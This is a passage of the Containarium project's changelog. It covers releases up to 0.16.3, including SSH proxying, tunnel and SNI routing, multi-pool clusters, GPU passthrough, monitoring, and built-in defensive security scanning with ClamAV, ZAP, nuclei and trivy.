- **Sentinel upstream key rotation no longer strands existing containers** ([#140](https://github.com/FootprintAI/Containarium/pull/140)) — when the sentinel VM was replaced (terraform `apply -replace`) it generated a new upstream keypair and pushed the new pubkey to backend via `POST /authorized-keys/sentinel`. The previous handler appended-if-missing, which left every existing container's `authorized_keys` with the OLD sentinel pubkey alongside (or, in the live failure, INSTEAD of) the new one. Handler now replaces the `# sshpiper sentinel upstream key` marker block instead of appending; idempotent on no-op; atomic via temp file + rename. Response gains a `rotated` counter for operator observability.
- **Demo cluster SSH path now works first-shot** ([#132](https://github.com/FootprintAI/Containarium/pull/132)) — three independent root causes were stacking and preventing the agent-driven demo flow from ever completing:
  - `IdentitiesOnly=yes` + `PreferredAuthentications=publickey` now baked into MCP `create_container`'s response ssh hint. Without them, OpenSSH offered every key in `~/.ssh/`; sshpiper's failtoban counted each rejected offer toward the ban budget.
  - sshpiperd failtoban tuned from `--max-failures 20` / `--ban-duration 1h` to `100` / `5m` — appropriate for an agent's pace, not an attacker's.
  - `terraform/modules/containarium/scripts/startup-spot.sh` now installs `/usr/local/bin/containarium-shell` + sudoers + `/etc/shells` entry + sshd Match block at deploy time. The daemon creates user accounts with `shell=containarium-shell`; the wrapper had never been installed, so sshd refused every login with "User X not allowed because shell /usr/local/bin/containarium-shell does not exist." This had been silently broken since the demo cluster's first deploy.
- **JWT-authenticate `/v1/backends`** ([#122](https://github.com/FootprintAI/Containarium/pull/122)) — endpoint was unauthenticated.
- **`postgresPassthroughStore` unexported + dead helpers removed** ([#144](https://github.com/FootprintAI/Containarium/pull/144), [#146](https://github.com/FootprintAI/Containarium/pull/146)) — `PassthroughStore` is the public interface; the postgres implementation is now lowercase + internal. `FindCoreContainers`, `HasRole` removed.
- **DI cleanup for `incus.Backend`** ([#141](https://github.com/FootprintAI/Containarium/pull/141)) — post-extraction follow-ups: `container.Manager` takes `incus.Backend` (interface) instead of `*incus.Client`; `Backend` interface extends to cover `UpdateContainerConfig` and `GetRawInstance`.
- **Transfer tools UX** ([#154](https://github.com/FootprintAI/Containarium/pull/154)) — `~/` in `remote_path` is now expanded to `/home/<user>/` (previously created a literal `~` directory); `sync` excludes `.env*` by default to prevent silently clobbering per-environment config.
- **`gce-demo` first-deploy fixes** ([#128](https://github.com/FootprintAI/Containarium/pull/128), [#129](https://github.com/FootprintAI/Containarium/pull/129)) — Zabbly incus package renames (`incus-tools` → `incus`), stale ZFS pool cleanup on the fresh-install branch, binary URL derived from `containarium_version`, `spot_vm_external_ip=true` so apt-install works pre-Cloud-NAT, smoke-test script fixes.
- **`gateway/keys_handler` gosec hardening** — `#nosec G304` annotations with rationale on legitimate path-construction sites; `#nosec G204` on `exec.Command` calls whose args are argv-only (not shell-evaluated); unhandled-error fix on `json.NewEncoder().Encode()` (intentional discard now explicit). Cleared all gosec findings.

### Internal

- 14 staging branches deleted post-merge (`extraction/phase-1` through `extraction/phase-5`, `merge/extraction-into-main`, plus per-feature branches once their PRs landed). Main is now the only long-running branch.

## [0.16.3] - 2026-05-09

### Added
- **PROXY protocol v2 support — real client IP propagation through TLS-passthrough hops.** Containers behind the sentinel previously saw only the immediate proxy peer (`X-Forwarded-For: ::1` for the loopback hop). Now, with `containarium sentinel --proxy-protocol` and `containarium daemon --proxy-protocol --proxy-protocol-trusted=<sender-CIDR>`, every hop carries a PROXY v2 header so the daemon's HTTP server can recover the real client address and emit an accurate `X-Forwarded-For` to upstream containers. See [docs/PROXY-PROTOCOL.md](docs/PROXY-PROTOCOL.md). ([#105](https://github.com/FootprintAI/Containarium/pull/105), [#106](https://github.com/FootprintAI/Containarium/pull/106), [#107](https://github.com/FootprintAI/Containarium/pull/107), [#108](https://github.com/FootprintAI/Containarium/pull/108))
  - **Sentinel side** (#105): `WriteProxyV2` hand-rolled IPv4/IPv6 PROXY v2 encoder; `--proxy-protocol` CLI flag (off by default); header injected in `buildSNIRoutingHandler` before the bidirectional `io.Copy`. Covers all three forwarding sub-paths (yamux tunnel, in-VPC TCP dial, fallback). Real-Caddy e2e gated by `proxyproto_real_caddy` build tag; CI workflow `proxyproto-e2e.yml`.
  - **Daemon srv0 wrapper** (#106): `--proxy-protocol` and `--proxy-protocol-trusted` CLI flags; `ProxyManager.EnableProxyProtocol(trustedCIDRs)` installs a `[proxy_protocol, tls]` `listener_wrappers` chain plus `trusted_proxies` on the running Caddy. Empty/wildcard CIDR lists are rejected. Uses atomic `getFullConfig` + `loadConfig` so other srv0 fields (`listen`, `routes`, `automatic_https`, etc.) are preserved.
  - **Daemon caddy-l4 wrapping-aware lifecycle** (#107): the L4 server is produced in pattern B shape (one outer route with handlers `[layer4.handlers.proxy_protocol, layer4.handlers.subroute]`) when `--proxy-protocol` is set. `ActivateL4`, `getRoutes`, `putRoutes` are all wrapping-aware so `RouteSyncJob`'s CRUD operations on the inner subroute don't undo the wrapper. SNI passthrough routes inside the subroute keep working both with and without a leading PROXY header (deploy-gap safe). Catchall to the HTTP server emits `proxy_protocol: "v2"` so srv0's listener_wrapper can recover the source.

## [0.16.2] - 2026-05-08

### Fixed
- **`containarium-shell` breaks collaborator SSH logins** (`scripts/setup-peer-user.sh`): The shell script derived the target container as `${USERNAME}-container`, so a collaborator account `voice-dev-container-test` resolved to `voice-dev-container-test-container` (nonexistent), producing `Error: Container not found` on every login. Collaborator accounts follow the `<owner>-container-<collaborator>` naming pattern; the container is `<owner>-container`. Fix: if the primary container lookup fails, strip the trailing `-<collaborator>` suffix with `${USERNAME%-*}` and retry. Regular owner accounts (`voice-dev` → `voice-dev-container`) are unaffected. Existing deployments must re-push the script to each node (GCP spot VM and peer nodes).

## [0.16.1] - 2026-05-06

### Fixed
- **Jump server account missing sudoers entry** (`internal/container/jump_server.go`): `CreateJumpServerAccount` (the path used when the daemon auto-creates a container's host user) wrote `useradd` and the SSH key but never wrote `/etc/sudoers.d/containarium-<user>`. The user's `containarium-shell` then hit a password prompt on every SSH because `sudo incus exec` had no NOPASSWD rule. `EnsureJumpServerAccount` (a separate entry point) already had the sudoers write; this brings the primary path to parity. Symptom: `ssh <user>` returned `[sudo] password for <user>:` and hung. Existing host users on running daemons stay broken until the operator writes the sudoers file manually (see `setup-peer-user.sh`) or the daemon recreates them.

## [0.16.0] - 2026-05-06

### Added
- **Multi-pool architecture** — One sentinel can now front multiple independent Containarium clusters, each with its own primary VM, peers, core stack, and subdomain. See [docs/MULTI-POOL.md](docs/MULTI-POOL.md).
  - **Pool tag on peers** — `containarium tunnel --pool=<name>` and `setup-peer.sh --pool=<name>` propagate a pool tag through the tunnel handshake to `TunnelSpot` and `Backend`. `GET /sentinel/peers?pool=<name>` filters by tag (omitting the param keeps the back-compat behavior of returning all peers).
  - **Pool-scoped peer discovery** — `containarium daemon --pool=<name>` makes the primary's `PeerPool.discover()` append `?pool=` to its sentinel call, so a primary sees only its own pool's peers.
  - **Primary self-registration** — `containarium daemon --public-hostname=<host> --public-port=<port>` makes the daemon `POST /sentinel/primaries` at startup, heartbeat every 30s, and `DELETE` on shutdown. Sentinel evicts entries that miss heartbeats for 90s. The sentinel auto-fills the primary's IP from the request's `RemoteAddr` so the daemon doesn't need to know its own routable address.
  - **SNI-based routing on the sentinel** — The HTTPS dispatcher peeks the TLS ClientHello SNI and looks up the matching primary via the registry, forwarding TCP bytes (still TLS passthrough) to that primary's IP:port. Connections with no SNI, malformed handshakes, or unregistered hostnames fall back to the existing single-backend forwarding — fully back-compat for unpooled deployments.
  - **Hostname aliases for app domains** — `--public-aliases foo.example,bar.example` (also `Primary.Aliases` in the registry) lets a primary advertise every hostname its Caddy serves, not just its own subdomain. The SNI router matches against `Hostname` plus all `Aliases`, so app domains like `api.example.com` route to the correct pool's primary instead of falling through to the legacy single-backend default.
  - **Primary registration via tunnel handshake** — `containarium tunnel --public-hostname=<host> --public-aliases=… --public-port=443` (also exposed in `setup-peer.sh`) tells the sentinel to promote that tunnel into a primary registry entry pointing at its loopback alias. Lets a primary VM behind NAT/Tailscale register itself without needing direct HTTP access to `/sentinel/primaries`. The tunnel disconnect cleans up the primary entry automatically. SNI routing then forwards inbound TLS bytes back through the same tunnel.
  - **Token-bound pool authorization** — `containarium sentinel --tunnel-token-policy <token>=<pool1>,<pool2>` (repeatable) replaces "any token can claim any pool" with explicit `token → []allowed_pools` rules. A token restricted to `lab` can no longer register a tunnel claiming `pool=prod`. The legacy `--tunnel-token` keeps working as a wildcard rule (any pool allowed). Use `*` as a pool name for explicit wildcard. Adds a typed `Pool` (Go `type Pool string`) with a `PoolAny` constant so the policy rules and registry lookups can't be confused with hostnames or other strings.
  - **SNI router uses yamux for tunneled primaries** — When a primary is tunnel-promoted (slice 6), its `IP` is a sentinel-side loopback alias. Going through a TCP listener on that alias would conflict with the sentinel's own ConnMux on `:443`. Slice 8 fixes this: the SNI dispatcher detects `Primary.BackendID != ""` and uses `TunnelRegistry.DialTunnel(spotID, port)` to open a yamux stream straight to the primary's local port, bypassing any sentinel-side TCP listener for that port. The tunnel server also skips binding a loopback proxy listener for `PublicPort` to avoid the noisy "address already in use" log line.

### Fixed
- **Tunnel handshake over-read corrupts yamux** — `readHandshake` and `readHandshakeResponse` used `json.NewDecoder` over the raw connection. Its internal buffer can swallow bytes that arrive in the same TCP packet as the JSON (e.g., the yamux SYN frame the sentinel writes immediately after the handshake response when keysync starts). Those buffered bytes are unreachable once the decoder is discarded, so yamux's frame reader misaligns and produces `Invalid protocol version: <byte>` errors — observed in production when a backend host reconnected under load and saw `version: 71` (the `'G'` from a buffered HTTP `GET`). Fix: read line-delimited (newline-terminated) JSON, leaving any subsequent bytes on the underlying reader for yamux. Both sides updated. Latent bug present since the original tunnel implementation; not specific to slice 8 even though the slice 8 deploy is what surfaced it.
- **Tunnel-promoted primaries decay after 90s TTL** — `PrimaryRegistry.All()` evicts entries whose `LastHeartbeat` is older than `PrimaryTTL` (90s). Tunnel-promoted primaries (slice 6) only get `LastHeartbeat` set at handshake time and have no heartbeat refresher, so they silently drop out of `/sentinel/primaries` 90s after registration even though the yamux session stays up. Fix: skip TTL eviction for entries with `BackendID` set. Their lifetime is tied to the yamux session via `OnTunnelConnect` / `OnTunnelDisconnect` (`UnregisterByBackendID`); TTL is for HTTP-registered primaries that may have died without `DELETE`'ing.
- **Lab pool bring-up: 4 issues caught while standing up first tunneled primary**
  - **Subnet drift between `--network-subnet` flag and actual incusbr0** (`internal/cmd/daemon.go`): Incus' `EnsureNetwork` is idempotent and won't change a pre-existing bridge's subnet. The daemon used to trust the flag value and pass it as `HostIP` for Caddy reverse_proxy upstreams, traffic-collector network filter, etc. — when the bridge's actual subnet differed (e.g., `10.52.59.0/24` from `incus admin init --auto` vs `--network-subnet=10.0.4.1/24`), Caddy proxied to a non-existent gateway and returned silent 502s. Fix: after `InitializeInfrastructure`, query `GetNetworkSubnet("incusbr0")` and use that as the authoritative subnet, logging the override if different.
  - **Port forwarder missing OUTPUT-chain DNAT** (`internal/network/portforward.go`): tunnel-promoted primaries (slice 6) have the tunnel client receive a yamux stream and dial `127.0.0.1:443` to forward bytes locally. PREROUTING DNAT alone doesn't catch local-origin packets; OUTPUT chain is needed. Added `ensureOutputRule(port)` alongside the existing `ensurePreRoutingRule(port)`, with per-rule idempotency so an upgraded deploy with PREROUTING but not OUTPUT picks up the missing rule on next setup.
  - **`route_localnet=1` not enabled** (`internal/network/portforward.go`): even with the OUTPUT DNAT in place, the kernel's default `route_localnet=0` refuses to route `127.0.0.0/8` packets out a non-loopback interface. The port forwarder now sets `net.ipv4.conf.all.route_localnet=1` at runtime and persists it via `/etc/sysctl.d/99-containarium-route-localnet.conf`.
  - **Caddy TLS app missing on first install** (`internal/app/proxy.go`): `ProvisionTLS` PATCHed `/config/apps/tls/automation/policies` directly, but on a fresh Caddy `apps.tls` is `null` — Caddy returned 400 `invalid traversal path`. The `ensureTLSApp` helper already existed (creates `apps.tls` with a default ACME policy via PUT) but wasn't being called from `ProvisionTLS`. Wired it in, and made the null check robust to Caddy's `"null\n"` (with trailing whitespace) response.
  - **Port forwarder runs before Caddy spawned** (`internal/server/dual_server.go`): on first install, the daemon's auto-detect-Caddy step at startup runs BEFORE `EnsureCaddy` spawns the Caddy container. The auto-detect logged a warning and skipped port-forward setup; first deploys required a daemon restart to pick it up. Fix: re-run `PortForwarder.SetupPortForwarding` immediately after `EnsureCaddy` succeeds.
- **Postgres restart policy missing on auto-detected containers** (`internal/server/dual_server.go`): when the daemon auto-detects an existing `containarium-core-postgres` container (the path used by primaries running without `--app-hosting`, e.g. prod), it just records the connection string and never invokes `ensurePostgresRestartPolicy()`. Result: postgres has no `Restart=on-failure` systemd override, and an OOM kill leaves it down indefinitely (we hit a 12-day silent outage that took down Grafana). Fix: re-apply the policy on the auto-detect path; idempotent.
- **GPU device passthrough breaks across kernel upgrades** (`internal/incus/client.go`, `internal/container/manager.go`): containers were configured with `gpu: { id: "0", type: gpu }`, where `id` is Incus' DRM card minor index. When a kernel upgrade renumbers DRM minors (observed on a backend host across a `6.8.0-110` → `6.8.0-111` point-release, where the GPU's DRM minor moved from `card0` to `card1`), every container with `id: "0"` fails to start with `Failed to detect requested GPU device`. Fix: new `Client.ResolveGPUInputToPCI()` resolves the user's `--gpu N` (positional index) or PCI string into the GPU's PCI address at container creation time. Containers always get pinned by PCI, which is stable across reboots and kernel changes. Existing containers with `id`-based config aren't auto-migrated; document the manual fix in the runbook (see `incus config device set <name> gpu pci=<addr>`).
- **Lab pool SSH lands at host nologin instead of inside the container** (`scripts/install-lab-phase-b.sh`, `internal/container/jump_server.go`): the lab install script never installed `/usr/local/bin/containarium-shell`, so the daemon's `getUserShell()` fell back to `/usr/sbin/nologin` when creating per-container host users. SSH then authenticated successfully but the upstream sshd ran nologin and printed "This account is currently not available." Fix: install-lab-phase-b.sh now installs the wrapper and writes `/etc/motd` with the standard Containarium banner labelled `${POOL} pool` (idempotent — both steps no-op if already in place). The daemon also stops writing `~/.hushlogin` when creating users; the host MOTD *is* the Containarium banner and was the only signal that the session was going through the proxy hop. Existing per-container host users keep their stale `.hushlogin` until manually removed.

### Added
- **GPU stacks** — New `gpu` (nvidia-utils-570, CUDA toolkit, cuDNN) and `gpu-docker` (CUDA + Docker CE + nvidia-container-toolkit) stacks for container provisioning
- **Peer metrics federation** — Local metrics collector pushes peer container and system metrics to VictoriaMetrics with `backend_id` labels; Grafana dashboard adds Backend Node dropdown and per-node panels
- **Container provisioning state** — New `CONTAINER_STATE_PROVISIONING` proto enum shows stack installation progress during async container creation
- **Auto ClamAV scan** — Newly created containers are automatically enqueued for ClamAV scanning with a 2-minute delay
- **Peer API forwarding** — Sentinel forwards metrics, system info, security summary, and container traffic requests to peer backends with service token auth
- **Per-backend system info** — `backend_id` field on SystemInfo and `peers` field on GetSystemInfoResponse for multi-backend visibility
- **ZFS backup** — `setup-gpu-host.sh` auto-detects disks, creates HDD RAID1 mirror as `incus-backup` pool, installs daily ZFS backup cron

### Changed
- **Grafana dashboard** — Reorganized with `$backend` template variable, "Node Metrics" row (CPUs, containers, memory, disk, load), and "Container Metrics" row with per-backend filtering
- **setup-gpu-host.sh** — Rewritten with `--data-disk`, `--backup-disks`, `--yes` flags and auto-detection of unused NVMe/HDD disks
- **containarium-shell** — Added ASCII banner for interactive sessions, non-interactive `-c` command support, and auto-detected incus binary path for sudoers

### Fixed
- **SSH non-interactive command forwarding** — `containarium-shell` now handles `-c "command"` arguments from sshpiper exec forwarding, in addition to `SSH_ORIGINAL_COMMAND`
- **sshpiper authorized_keys parsing** — Strip blank lines and comments before writing; sshpiper's parser stopped at blank lines, preventing key matching
- **Tunnel loopback IP reuse** — Reconnecting tunnel clients reuse their previous loopback IP, preventing stale sshpiper config and SSH failures during reconnects
- **Tunnel clean shutdown** — Close yamux session on context cancel to avoid 90-second SIGKILL timeout
- **Peer metrics parsing** — Use `protojson.Unmarshal` for gRPC-gateway enum strings and `json.Number` for quoted numeric values

## [0.14.0] - 2026-03-28

### Added
- **Multi-backend peer operations** — Resize, CleanupDisk, and Collaborator operations (Add/Remove/List) now forward to peer backends when the container is not local
- **Terminal WebSocket peer routing** — Terminal sessions proxy to peer backends transparently via `PeerTerminalProxy` interface; the gateway bridges WebSocket connections between client and peer
- **Per-backend system info API** — New `GET /v1/backends/{id}/system-info` endpoint returns CPU, memory, disk, and GPU info for a specific backend
- **GPU system info** — `GPUVendor` and `GPUModel` proto enums, `GPUInfo` message with vendor/model/driver/CUDA/VRAM fields, populated from Incus server resources
- **Web UI node filter and search** — Real-time search by name/username/IP, node dropdown filter (when multiple backends), filtered count display, backend chip on grid cards
- **Web UI backend resource selector** — Toggle button group on System Resources card to view CPU/memory/disk/GPU stats per backend, with auto-refresh
- **SSH container proxy (`containarium-shell`)** — Login shell that proxies SSH sessions into containers via `incus exec`, enabling unified `ssh user@sentinel` for all backends including firewalled/NAT hosts
- **Setup script** `scripts/setup-ssh-container-proxy.sh` — Installs containarium-shell, sudoers rule, and /etc/shells entry

### Fixed
- **Tunnel SSH port conflict** — Tunnel server uses port 20022 for SSH proxy listeners on loopback aliases, preventing conflict with sshpiper's `*:22` binding on the sentinel
- **NVIDIA GPU model name** — Fixed duplicate brand prefix in model name string from Incus nvidia sub-struct


### Added
- **OWASP ZAP web application scanning** — New "ZAP Scan" tab under Security for automated web application vulnerability scanning of all exposed Containarium endpoints.
  - Full gRPC service with 8 RPCs: trigger scan, list scans, list alerts, get summary, suppress alert, get config, download report, install ZAP
  - PostgreSQL persistence with 3 tables (`zap_scan_runs`, `zap_alerts`, `zap_scan_jobs`) and fingerprint-based alert deduplication
  - Async job queue with 2 concurrent workers and configurable scan interval (default 30 days)
  - Spider + active scan per target URL via ZAP daemon REST API running inside the security container
  - HTML/JSON report generation and download per scan run
  - React UI with summary cards, alert table with risk/status filters, pagination, suppress dialog, CSV/JSON export, scan history with report download, and one-click ZAP installation
  - Proto definitions (`proto/containarium/v1/zap.proto`), server implementation, and REST gateway
- **Pentest findings download** — Download all filtered pentest findings as CSV or JSON from the Security > Pentest tab. The download respects current severity/category/status filters and fetches up to 1000 findings per target type.

### Changed
- **Security tools moved to container** — nuclei, trivy, and ZAP now install and run inside the `containarium-core-security` container instead of the host filesystem, freeing ~290MB on the root disk. The pentest installer, nuclei module, and trivy module all use `incus exec` to operate inside the container. Trivy mounts target container rootfs via disk devices.

### Fixed
- **Port-scan findings misclassified as domain findings** — The `ports` scanner module now only runs on container targets, preventing open-port findings from appearing under "Domain Findings". Existing misclassified findings are automatically reclassified on startup.

## [v0.13.0] - 2026-03-15

### Added
- **Penetration testing system** — Built-in security scanner with 7 modules that scan container endpoints and dependencies:
  - **Built-in modules**: `ports` (open port detection), `headers` (HTTP security header audit), `tls` (weak protocol/cipher/cert checks), `web` (exposed .env/.git/debug endpoints), `dns` (dangling CNAMEs, missing SPF/DMARC/DKIM)
  - **External tool modules**: `nuclei` (template-based vulnerability scanning) and `trivy` (container filesystem CVE scanning via rootfs inspection) — auto-installable from the UI
  - 8 gRPC/REST endpoints (`/v1/pentest/*`): trigger scans, list findings with severity/category/status filters, suppress findings, view scan history, install tools
  - Async job queue with 5 concurrent workers, SHA-256 fingerprint-based finding deduplication, scheduled scans (default 24h), 90-day retention
  - Proto definitions (`proto/containarium/v1/pentest.proto`), server implementation, and web UI (Security > Pentest tab)
- **Demo page: Alerts, Audit, and Pentest tabs** — Complete demo coverage with mock data for all tabs including alert rules, webhook delivery history, audit logs, and grouped pentest findings.

### Changed
- **Pentest findings grouped by container** — The Security > Pentest tab now groups findings by container name instead of showing a flat list. Each group has a collapsible header showing the container name and finding count, sorted by most findings first.
- **README screenshots updated** — Replaced numbered screenshots with descriptive names; added Alerts and Audit sections.
- **Next.js upgraded to 16.1.6** — Security update addressing CVE-2025-66478 (RCE), CVE-2025-55182/55183/55184 (RSC vulnerabilities), and CVE-2026-23864 (DoS).

## [v0.12.0] - 2026-03-15

### Added
- **Alerting system with vmalert + Alertmanager** — Metric-based alerting integrated into the daemon via VictoriaMetrics vmalert (v1.108.1) and Prometheus Alertmanager (v0.27.0), running inside the `core-victoriametrics` container.
  - 9 default alert rules: `HighMemoryUsage`, `HighDiskUsage`, `DiskAlmostFull`, `HighCPULoad`, `MetricsCollectionDown`, `ContainerHighMemory`, `ContainerHighCPU`, `ContainerStopped`, `NoRunningContainers`
  - Custom alert rule CRUD via gRPC/REST API (`/v1/alerts`) with PostgreSQL persistence
  - Webhook notifications with optional HMAC-SHA256 payload signing (`X-Containarium-Signature` header) via an internal relay
  - Webhook delivery history tracking (`/v1/system/alerting/deliveries`) with 1000-row / 30-day retention
  - Idempotent setup — detects existing vmalert install and only updates rules on restart
- **Alerts web UI** (`/webui/alerts/`) — Full management interface with tabs for default rules, custom rules, and delivery history. Clickable rule rows open a detail dialog showing the full PromQL expression, equivalent vmalert YAML, and a PromQL writing guide. Webhook configuration dialog with HMAC secret generation and inline verification code examples (Python, Go, Node.js).
- **Alert proto definitions** (`proto/containarium/v1/alert.proto`) — 8 new RPCs: `CreateAlertRule`, `ListAlertRules`, `GetAlertRule`, `UpdateAlertRule`, `DeleteAlertRule`, `GetAlertingInfo`, `UpdateAlertingConfig`, `TestWebhook`, `ListWebhookDeliveries`
- **OCI runtime wrapper for Docker cgroup limit injection** — Registers a custom OCI runtime (`containarium-runtime`) as Docker's default via `daemon.json`. Intercepts every `runc create` — from CLI, Compose v2, or API — and injects LXC memory/CPU cgroup limits into the OCI spec. Also bind-mounts LXCFS-backed `/proc` files (`meminfo`, `cpuinfo`, `stat`, etc.) so tools like `free` and `top` report correct values inside nested containers. See [`docs/OCI-RUNTIME-CGROUP-INJECTION.md`](docs/OCI-RUNTIME-CGROUP-INJECTION.md).
- **Automatic OCI runtime upgrade on daemon startup** — `UpgradeCgroupWrappers()` now installs the OCI runtime on all existing Docker containers, in addition to CLI wrappers
- **Caddy L4 SNI-based TLS passthrough** — mTLS gRPC services are now exposed on `:443` via SNI hostname routing, eliminating the need for per-port GCP firewall rules and sentinel iptables forwarding. Caddy L4 inspects the TLS ClientHello SNI field without decrypting, preserving end-to-end mTLS.
- **L4ProxyManager** (`internal/app/l4_proxy.go`) — manages Caddy L4 TLS passthrough routes via the admin API using atomic `/load` config replacement
- **Lazy L4 activation** — the L4 layer activates only when TLS passthrough routes exist in the database and deactivates automatically when all are removed
- **TLS Passthrough protocol** (`tls_passthrough`) — new route protocol in protobuf, route store, and sync job (`ROUTE_PROTOCOL_TLS_PASSTHROUGH = 5`)
- **Custom Caddy build with L4 plugin** — `setupCaddy()` now builds Caddy via xcaddy with `github.com/mholt/caddy-l4` instead of stock apt install
- **TLS Passthrough section in Network UI** — dedicated table section with VpnLockIcon showing SNI-routed connections on `:443`
- L4 config types (`CaddyL4App`, `CaddyL4Server`, `CaddyL4Route`, etc.) in `internal/app/caddy_types.go`

### Changed
- **Add Route form simplified** — removed the old "Passthrough (TCP/UDP)" route type selector; all routes now use a unified form with Protocol dropdown (HTTP / gRPC / TLS Passthrough)
- **RouteSyncJob** splits routes by protocol: HTTP/gRPC routes sync to ProxyManager, `tls_passthrough` routes sync to L4ProxyManager
- **HTTP server port handoff** — when L4 is active, the HTTP server moves from `:443` to `:8443` with `tls_connection_policies`; L4 catch-all routes non-matching SNI back to the HTTP server

### Fixed
- **Docker Compose v2 containers now see correct cgroup limits** — Previously, Compose v2 bypassed the CLI wrapper (it uses the Docker Engine API directly), so compose-managed containers saw the host's full resources instead of the LXC cgroup limits. The OCI runtime wrapper fixes this at the runc level.
- **`free` / `top` inside Docker containers now report correct memory** — LXCFS bind mounts are passed through from the LXC container into nested Docker containers via the OCI runtime

### Removed
- Old per-port TCP/UDP passthrough form in the Add Route dialog (replaced by TLS passthrough on `:443`)

## [v0.11.0] - 2026-03-11

### Added
- **ClamAV security scanning** — Full antivirus integration via a `containarium-core-security` container running ClamAV. Scans container root filesystems by mounting them read-only into the security container.
  - Persistent scan reports in PostgreSQL (`clamav_reports` table) with filtering by container, status, and date range
  - CSV export via `GET /v1/security/clamav-reports/export`
  - Per-container summary API (`GET /v1/security/clamav-summary`) with clean/infected/never-scanned counts
  - Automatic daily background scan cycle with 90-day report retention
- **Async scan job queue** — ClamAV scans now run asynchronously via a PostgreSQL-backed job queue (`scan_jobs` table), replacing the previous synchronous blocking approach.
  - `POST /v1/security/clamav-scan` returns immediately with queued job count instead of blocking for 10+ minutes
  - 3-worker pool processes scans concurrently, polling the queue with `FOR UPDATE SKIP LOCKED` for safe concurrent claiming
  - Automatic retries (up to 2) for transient failures (e.g., stale mount errors)
  - Jobs survive daemon restarts — pending/failed-retryable jobs resume automatically
- **Scan status API** — New `GET /v1/security/scan-status` endpoint returns real-time queue state: per-job details and aggregate pending/running/completed/failed counts
- **Security dashboard** — New `/security` page in the web UI
  - Summary cards: total, clean, infected, and never-scanned container counts
  - Container table sorted by severity (infected first), with expandable per-container scan history
  - Context-aware per-container scan action icons reflecting job queue state: hourglass (queued), spinner (running), green checkmark (completed), red error with tooltip (failed), scanner icon (idle)
  - Real-time scan progress bar with status counts, polls every 5 seconds during active scans
  - Date range picker for CSV report download
- **Core services section** — New panel in the web UI showing infrastructure container status (PostgreSQL, Caddy, VictoriaMetrics, ClamAV) via `GET /system/core-services`
- **Stack install CLI** — New `containarium install-stack` command for deploying predefined container stacks

### Changed
- **`SecurityService` proto** — New gRPC service with 4 RPCs: `ListClamavReports`, `TriggerClamavScan`, `GetClamavSummary`, `GetScanStatus`. Auto-registered on the gRPC-gateway for REST access.

## [v0.10.0] - 2026-03-09

### Added
- **Monitoring stack** — Auto-provision VictoriaMetrics + Grafana as a core service container (`containarium-core-victoriametrics`). A single consolidated dashboard is embedded in the web UI Monitoring tab via a `/grafana/` reverse proxy, rendered in kiosk mode with light theme.
  - System metrics: CPU load (1m/5m/15m), memory/disk gauges, running/stopped container counts
  - Per-container metrics: CPU usage (cores via `rate()`), memory, disk, network I/O
  - Grafana uses existing PostgreSQL for config database, file-based dashboard provisioning
- **OpenTelemetry metrics collector** — In-process OTel SDK pushes system and per-container metrics every 30s via OTLP/HTTP to VictoriaMetrics (`internal/metrics/otel.go`)
- **HTTP metrics middleware** — Tracks API request rate and latency histograms (`internal/metrics/http_middleware.go`)
- **`GetMonitoringInfo` API** — New gRPC/REST endpoint (`GET /v1/system/monitoring`) returning Grafana URL, VictoriaMetrics URL, and enabled status
- **Disk cleanup API** — Disk cleanup endpoint, route toggle, and URL-based tab routing (#42)
- **Stop container API** — Add stop container endpoint (#41)

### Fixed
- **Passthrough routes now persist across VM restarts** — TCP/UDP port-forwarding rules (iptables DNAT) were purely ephemeral and lost on VM recreation. They are now stored in PostgreSQL as the source of truth, mirroring the existing `RouteStore`/`RouteSyncJob` pattern for HTTP proxy routes (#39).
- **Subdomain concatenation** — Fix subdomain being incorrectly concatenated in certain configurations (#40)

## [0.9.1] - 2026-02-28

### Fixed
- **Boot disk size validation** — Lowered minimum from 100GB to 10GB to support production environments with small boot disks (e.g., sentinel VMs).

## [0.9.0] - 2026-02-28

### Changed
- **Terraform module consolidation** — Extracted all infrastructure resources into a reusable module at `terraform/modules/containarium/`. The dev consumer (`terraform/gce/`) and any production deployment can now consume a single source of truth via `git::` module source, eliminating config drift.
- **Startup scripts parameterized** — `fail2ban_whitelist_cidr` and `jwt_secret` are now Terraform template variables instead of hardcoded values, allowing the same scripts to serve different environments (e.g., `10.128.0.0/9` for default network vs `10.0.0.0/8` for VPC).
- **Sentinel runs in same region as spot VM** — Removed `sentinel_region`/`sentinel_zone` variables. Sentinel always deploys in the same zone as the spot VM, matching the production topology.
- **Go embed package rewritten** — Replaced broken `//go:embed` directives (Go doesn't allow `../` in embed paths) with `runtime.Caller()` + `os.ReadFile()` approach. Exports `TerraformDir()`, `ConsumerDir()`, `ModuleDir()` helpers.
- **E2E test updated** — Test workspace now copies the full `gce/` + `modules/` tree so relative module source paths resolve correctly.

### Added
- **`terraform/modules/containarium/`** — New shared Terraform module containing all GCE resources (VMs, firewall rules, disks, startup scripts). Parameterizes environment differences via variables:
  - `network_self_link` / `subnetwork_self_link` — VPC vs default network
  - `spot_vm_external_ip` — ephemeral IP vs Cloud NAT only
  - `enable_iap_firewall` / `enable_health_check_firewall` — production firewall rules
  - `enable_glb_backend` — unmanaged instance group for GLB
  - `jwt_secret` — REST API authentication (empty = auto-generate)
  - `fail2ban_whitelist_cidr` — internal network whitelist
  - `instance_tags` — customizable network tags
  - `spot_vm_name_suffix` — appended to instance name for spot VM (e.g., `-spot`)
- **Production consumer example** at `terraform/modules/containarium/examples/production-consumer/` showing how to consume the module with VPC networking, GLB backend, and IAP firewall rules.

### Removed
- **`horizontal-scaling.tf`** — Horizontal scaling (multiple independent jump servers behind an NLB) is incompatible with the sentinel architecture. Multi-region scaling uses one sentinel+spot pair per region instead.
- **`null_resource` provisioners** — Removed binary SCP provisioners (`copy_containarium_binary`, `copy_binary_to_sentinel`). Binary deployment now uses `containarium_binary_url` exclusively.
- **`ssh_private_key_path` variable** — No longer needed without SCP provisioners.
- **Horizontal scaling example tfvars** (`horizontal-scaling-3-servers.tfvars`, `horizontal-scaling-5-servers.tfvars`).

### Fixed
- **`zpool import -f` in startup-spot.sh** — Forces ZFS pool import when the pool was last used by a different system (common after spot VM recreation). Previously could fail silently.
- **Incus pre-removal in startup-spot.sh** — Removes Ubuntu 24.04's pre-installed Incus 6.0.0 before installing from Zabbly repo, avoiding package conflicts.

## [0.8.2] - 2026-02-28

### Added
